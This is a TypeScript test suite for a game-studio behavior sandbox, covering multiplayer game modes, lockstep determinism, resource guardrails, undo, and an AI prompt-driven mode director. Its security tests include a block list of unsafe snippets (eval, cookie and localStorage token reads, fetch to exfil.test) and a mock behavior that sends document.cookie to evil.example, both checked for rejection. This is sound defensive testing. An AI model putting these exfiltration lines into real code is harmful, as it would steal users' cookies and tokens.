// tests/behaviorSandbox.test.ts
//
// Wave 2 test suite covering:
//   - BehaviorSandbox static security audit (blocks eval, DOM, network, storage, infinite loops)
//   - Deterministic lockstep PRNG parity across peers
//   - All 6 multiplayer mode kernels (King of the Hill, Floor Is Lava, Arena Tag, Jump Pads, Orb Rush, Custom Pipeline)
//   - Hard CPU budget auto-pause (> 2 ms/tick) & entity ring-buffer cap (128 max)
//   - putBehavior / removeBehavior Ops + exact undo parity + validateProject + checkPublishable security
//   - AriaVibeDirector natural-language game mode prompts + DesktopLlmVibeAdapter tool parsing
//   - 5 instant playable creator Vibe starters (strictly outside first-party locked games)
//   - Kith Kart live behavior op & undo physics reset

import test from 'node:test';
import assert from 'node:assert/strict';
import {
  auditBehaviorCode,
  BehaviorSandbox,
  createModeBehavior,
  dryRunBehavior,
  MAX_ENTITIES_PER_BEHAVIOR,
  type BehaviorWorldHost,
  type SandboxPlayer,
} from '../services/gamestudio/behaviorSandbox';
import { AriaVibeDirector } from '../services/gamestudio/ariaVibeDirector';
import { parseVibeToolCallsJson } from '../services/gamestudio/desktopLlmVibeAdapter';
import { applyOp, History } from '../services/gamestudio/ops';
import { newProjectFor } from '../services/gamestudio/runtime';
import type { ScriptBehavior, Vec3 } from '../services/gamestudio/schema';
import { checkPublishable, isFirstPartyProject } from '../services/gamestudio/userTemplates';
import { validateProject } from '../services/gamestudio/validate';
import { VIBE_ARENA_STARTERS } from '../services/gamestudio/vibeStarters';
import { createState } from '../components/kithParty/engine';
import { applyKithStudioOp } from '../components/kithParty/studioVibeBridge';

function makeMockHost() {
  const impulses: Array<{ seat: number; vec: Vec3 }> = [];
  const spawned: Array<{ id: string; prefab: string; pos: Vec3 }> = [];
  const despawned: string[] = [];
  const toasts: string[] = [];
  const physicsCalls: any[] = [];
  const lookCalls: any[] = [];
  const host: BehaviorWorldHost = {
    applyImpulse: (seat, vec) => impulses.push({ seat, vec }),
    setPhysics: (p) => physicsCalls.push(p),
    setLook: (l) => lookCalls.push(l),
    spawnEntity: (id, prefab, pos) => spawned.push({ id, prefab, pos }),
    despawnEntity: (id) => despawned.push(id),
    toast: (msg) => toasts.push(msg),
  };
  return { host, impulses, spawned, despawned, toasts, physicsCalls, lookCalls };
}

test('auditBehaviorCode blocks unsafe patterns and infinite loops while allowing clean code', () => {
  assert.equal(auditBehaviorCode('// King of the Hill\n// radius 6m').ok, true);
  for (const bad of [
    'eval("alert(1)")',
    'new Function("return 1")()',
    'window.location = "https://evil.test"',
    'document.cookie',
    'fetch("https://exfil.test")',
    'localStorage.getItem("token")',
    'while (true) {}',
    'for (;;) {}',
    'obj.__proto__.polluted = 1',
    'postMessage({ hack: true }, "*")',
  ]) {
    const res = auditBehaviorCode(bad);
    assert.equal(res.ok, false, `Expected "${bad}" to be blocked`);
    assert.ok(res.blocked.length >= 1);
  }
});

test('BehaviorSandbox runs deterministically in lockstep across independent peer instances', () => {
  const m1 = makeMockHost();
  const m2 = makeMockHost();
  const sb1 = new BehaviorSandbox(m1.host, { seed: 999111 });
  const sb2 = new BehaviorSandbox(m2.host, { seed: 999111 });

  const bh = createModeBehavior('coin-rush', { center: [0, 0, 0], radius: 18, targetScore: 5 });
  assert.equal(sb1.putBehavior(bh).ok, true);
  assert.equal(sb2.putBehavior(bh).ok, true);

  assert.deepEqual(sb1.getVisuals().orbs, sb2.getVisuals().orbs);
});

test('King of the Hill scores uncontested holder, detects contested hill, declares winner, and resets cleanly', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host);
  const koth = createModeBehavior('king-of-the-hill', { center: [0, 0, 0], radius: 6, targetScore: 10 });
  assert.equal(sb.putBehavior(koth).ok, true);

  // Two players inside hill -> contested, no score gain
  const contestedHud = sb.tick(0.2, [
    { seat: 0, name: 'Alice', pos: [1, 0, 1], yaw: 0 },
    { seat: 1, name: 'Bob', pos: [-1, 0, -1], yaw: 0 },
  ]);
  assert.ok(contestedHud?.statusText.includes('CONTESTED'));
  assert.equal(sb.getVisuals().hillZone?.contested, true);
  assert.equal(contestedHud?.scores.find(s => s.seat === 0)?.score, 0);

  // Only Alice inside -> accumulates 5 pts/sec -> hits 10 pts in 2.0s (10 ticks of 0.2s)
  let hud = contestedHud;
  for (let i = 0; i < 11; i++) {
    hud = sb.tick(0.2, [
      { seat: 0, name: 'Alice', pos: [1, 0, 1], yaw: 0 },
      { seat: 1, name: 'Bob', pos: [20, 0, 20], yaw: 0 },
    ]);
  }
  assert.equal(hud?.winnerName, 'Alice');
  assert.ok(m.toasts.some(t => t.includes('ALICE WINS')));

  // Reset round clears winner & scores
  sb.resetRound();
  const afterReset = sb.tick(0.1, [{ seat: 0, name: 'Alice', pos: [20, 0, 20], yaw: 0 }]);
  assert.equal(afterReset?.winnerName, null);
  assert.equal(afterReset?.scores.find(s => s.seat === 0)?.score, 0);
});

test('Floor Is Lava rises over time, launches burning players, and scores elevated survivors', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host);
  const lava = createModeBehavior('floor-is-lava', { targetScore: 40 });
  lava.params = { startY: 0, maxY: 5, cycleSec: 10, targetScore: 40 };
  sb.putBehavior(lava);

  // Advance 3 seconds -> lava rises to ~2.5m
  let hud = null;
  for (let i = 0; i < 15; i++) {
    hud = sb.tick(0.2, [
      { seat: 0, name: 'Climber', pos: [0, 6, 0], yaw: 0 },
      { seat: 1, name: 'FloorGuy', pos: [4, 0.2, 0], yaw: 0 },
    ]);
  }
  assert.ok((hud?.lavaY ?? 0) > 1.5);
  assert.ok(m.impulses.some(i => i.seat === 1 && i.vec[1] >= 10), 'Floor player should get upward lava launch');
  const climberScore = hud?.scores.find(s => s.seat === 0)?.score ?? 0;
  const floorScore = hud?.scores.find(s => s.seat === 1)?.score ?? 0;
  assert.ok(climberScore > floorScore, 'Elevated survivor should outscore player in lava');
});

test('Arena Tag assigns IT, rewards runners, transfers IT on touch, and respects tag cooldown', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host, { seed: 42 });
  sb.putBehavior(createModeBehavior('tag', { targetScore: 100 }));

  const players: SandboxPlayer[] = [
    { seat: 0, name: 'Host', pos: [0, 0, 0], yaw: 0 },
    { seat: 1, name: 'Friend', pos: [20, 0, 0], yaw: 0 },
  ];
  // Wait out initial 1s tag grace period
  let hud = null;
  for (let i = 0; i < 6; i++) hud = sb.tick(0.2, players);
  const firstIt = hud?.itSeat;
  assert.ok(firstIt === 0 || firstIt === 1);
  const runnerSeat = firstIt === 0 ? 1 : 0;
  assert.ok((hud?.scores.find(s => s.seat === runnerSeat)?.score ?? 0) >= 3);

  // Move them right next to each other -> tag transfer!
  hud = sb.tick(0.2, [
    { seat: 0, name: 'Host', pos: [5, 0, 5], yaw: 0 },
    { seat: 1, name: 'Friend', pos: [5.5, 0, 5], yaw: 0 },
  ]);
  assert.equal(hud?.itSeat, runnerSeat);
  assert.ok((hud?.scores.find(s => s.seat === firstIt)?.score ?? 0) >= 10);

  // Immediately next tick while still adjacent -> cooldown prevents instant re-tag
  const hud2 = sb.tick(0.1, [
    { seat: 0, name: 'Host', pos: [5, 0, 5], yaw: 0 },
    { seat: 1, name: 'Friend', pos: [5.5, 0, 5], yaw: 0 },
  ]);
  assert.equal(hud2?.itSeat, runnerSeat);
});

test('Jump Pad Chaos launches players stepping on a pad and Orb Rush collects orbs to win', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host, { seed: 7 });
  sb.putBehavior(createModeBehavior('jump-pad-chaos', { center: [0, 0, 0], radius: 10 }));
  const firstPad = sb.getVisuals().pads[0];
  assert.ok(firstPad);

  sb.tick(0.1, [{ seat: 0, name: 'Jumper', pos: [...firstPad.pos] as Vec3, yaw: 0 }]);
  assert.ok(m.impulses.some(i => i.seat === 0 && i.vec[1] >= 15));

  const m2 = makeMockHost();
  const sb2 = new BehaviorSandbox(m2.host, { seed: 7 });
  sb2.putBehavior(createModeBehavior('coin-rush', { center: [0, 0, 0], radius: 12, targetScore: 2 }));
  const orb1 = [...sb2.getVisuals().orbs[0].pos] as Vec3;
  let hud = sb2.tick(0.1, [{ seat: 0, name: 'Runner', pos: orb1, yaw: 0 }]);
  assert.equal(hud?.scores.find(s => s.seat === 0)?.score, 1);
  const orb2 = [...sb2.getVisuals().orbs[1].pos] as Vec3;
  hud = sb2.tick(0.1, [{ seat: 0, name: 'Runner', pos: orb2, yaw: 0 }]);
  assert.equal(hud?.winnerName, 'Runner');
});

test('Custom declarative pipeline executes safe steps without eval', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host);
  const custom: ScriptBehavior = {
    id: 'bh_custom',
    name: 'Gravity Pulse',
    enabled: true,
    summary: 'Sets moon gravity at start and launches players near origin.',
    mode: 'custom-pipeline',
    hooks: ['onStart' as any, 'onTick'].filter(h => h === 'onTick') as ['onTick'],
    code: '// declarative pipeline',
    steps: [
      { id: 's1', trigger: 'onStart', action: 'setPhysics', physics: { gravity: -2.0 } },
      { id: 's2', trigger: 'onPlayerNear', center: [0, 0, 0], radius: 3, action: 'applyImpulse', impulse: [0, 14, 0] },
      { id: 's3', trigger: 'onPlayerNear', center: [0, 0, 0], radius: 3, action: 'awardScore', points: 10 },
      { id: 's4', trigger: 'onScoreReached', score: 10, action: 'declareWinner', message: 'Center Champion!' },
    ],
  };
  assert.equal(sb.putBehavior(custom).ok, true);
  const hud = sb.tick(0.1, [{ seat: 0, name: 'Hero', pos: [0.5, 0, 0.5], yaw: 0 }]);
  assert.equal(m.physicsCalls[0]?.gravity, -2.0);
  assert.ok(m.impulses.some(i => i.vec[1] === 14));
  assert.equal(hud?.winnerName, 'Hero');
});

test('Guardrails: hard CPU budget auto-pauses slow behavior and entity pool caps at 128 FIFO', () => {
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host, { maxTickMs: 2.0 });
  sb.putBehavior(createModeBehavior('king-of-the-hill'));

  // Entity ring-buffer cap: spawning 200 entities keeps <= 128 active and despawns oldest 72
  for (let i = 0; i < 200; i++) {
    sb.spawnManagedEntity('mode_koth', 'crate', [i, 0, 0]);
  }
  assert.equal(sb.getSpawnedCount('mode_koth'), MAX_ENTITIES_PER_BEHAVIOR);
  assert.equal(m.despawned.length, 200 - MAX_ENTITIES_PER_BEHAVIOR);

  // Simulated CPU budget overrun (> 2.0 ms) auto-pauses behavior cleanly
  sb._setSimulatedCostMsForTest('mode_koth', 4.2);
  const hud = sb.tick(0.05, [{ seat: 0, name: 'Host', pos: [0, 0, 0], yaw: 0 }]);
  assert.ok(hud?.pausedError?.includes('exceeded 2.0 ms/tick budget'));
});

test('putBehavior / removeBehavior Ops undo cleanly, AriaVibeDirector dry-runs modes, and checkPublishable enforces audit', async () => {
  const proj = newProjectFor('rift-mp-arena', 'My Vibe Arena');
  const lvlId = proj.levels[0].id;
  const hist = new History(proj);

  const director = new AriaVibeDirector();
  const turn = await director.direct({
    prompt: 'Start King of the Hill to 30 points with lunar gravity',
    project: hist.project,
    levelId: lvlId,
    anchorPos: [2, 0, -4],
  });
  assert.equal(turn.ok, true);
  assert.ok(turn.op);
  assert.ok(turn.qaNotes.some(n => n.includes('Sandbox dry-run OK')));

  hist.apply(turn.op!);
  assert.equal(hist.project.levels[0].behaviors?.length, 1);
  assert.equal(hist.project.levels[0].behaviors?.[0].mode, 'king-of-the-hill');
  assert.equal(hist.project.levels[0].behaviors?.[0].params?.targetScore, 30);
  assert.equal(hist.project.levels[0].physics?.gravity, -1.62);
  assert.equal(validateProject(hist.project).ok, true);
  assert.equal(checkPublishable(hist.project).ok, true);

  // Single undo reverts both behavior and lunar gravity cleanly
  hist.undo();
  assert.equal(hist.project.levels[0].behaviors, undefined);
  assert.equal(hist.project.levels[0].physics, undefined);

  // Desktop LLM adapter parses put_behavior tool calls cleanly
  const llmCalls = parseVibeToolCallsJson('```json\n[{"tool":"put_behavior","mode":"floor-is-lava","targetScore":45}]\n```');
  assert.equal(llmCalls.length, 1);
  assert.equal(llmCalls[0].tool, 'put_behavior');

  // Direct unsafe behavior injection is rejected by dryRunBehavior & checkPublishable
  const evilBehavior: ScriptBehavior = {
    ...createModeBehavior('tag'),
    code: 'fetch("https://evil.example/steal?c=" + document.cookie)',
  };
  assert.equal(dryRunBehavior(evilBehavior).ok, false);
  const poisoned = applyOp(proj, { op: 'putBehavior', levelId: lvlId, behavior: evilBehavior }).project;
  const pub = checkPublishable(poisoned);
  assert.equal(pub.ok, false);
  assert.ok(pub.errors.some(e => e.includes('security audit')));
});

test('All 5 Wave 2 Vibe Arena Starters are valid, publishable, and strictly outside locked first-party games', () => {
  assert.equal(VIBE_ARENA_STARTERS.length, 5);
  for (const s of VIBE_ARENA_STARTERS) {
    const p = s.make();
    assert.equal(isFirstPartyProject(p), false, `${s.id} must be a creator template, never first-party`);
    const v = validateProject(p);
    assert.equal(v.ok, true, `${s.id} validation failed: ${v.errors.map(e => e.message).join(', ')}`);
    const pub = checkPublishable(p);
    assert.equal(pub.ok, true, `${s.id} must be publishable: ${pub.errors.join(', ')}`);
    assert.ok((p.levels[0].behaviors?.length ?? 0) >= 1, `${s.id} should include a live game mode behavior`);
  }
  // Confirm first-party projects stay locked
  assert.equal(isFirstPartyProject(newProjectFor('rift-realm')), true);
  assert.equal(isFirstPartyProject(newProjectFor('lexicon')), true);
});

test('Kith Kart studio bridge handles putBehavior, removeBehavior, and live physics undo reset', () => {
  const state = createState('circuit', ['moki', 'zippi']);
  const m = makeMockHost();
  const sb = new BehaviorSandbox(m.host);

  assert.equal(
    applyKithStudioOp(state, { op: 'setPhysics', levelId: 'crestfall', physics: { gravity: -1.62 } }, null, sb),
    true,
  );
  assert.ok((state.vibe?.gravityScale ?? 1) < 0.25);

  // Undo op passes `{ gravity: undefined }` -> must restore Earth gravityScale = 1
  assert.equal(
    applyKithStudioOp(state, { op: 'setPhysics', levelId: 'crestfall', physics: { gravity: undefined } }, null, sb),
    true,
  );
  assert.equal(state.vibe?.gravityScale, 1);

  assert.equal(
    applyKithStudioOp(state, { op: 'putBehavior', levelId: 'crestfall', behavior: createModeBehavior('coin-rush') }, null, sb),
    true,
  );
  assert.equal(sb.listBehaviors().length, 1);

  assert.equal(
    applyKithStudioOp(state, { op: 'removeBehavior', levelId: 'crestfall', behaviorId: 'mode_coinrush' }, null, sb),
    true,
  );
  assert.equal(sb.listBehaviors().length, 0);
});
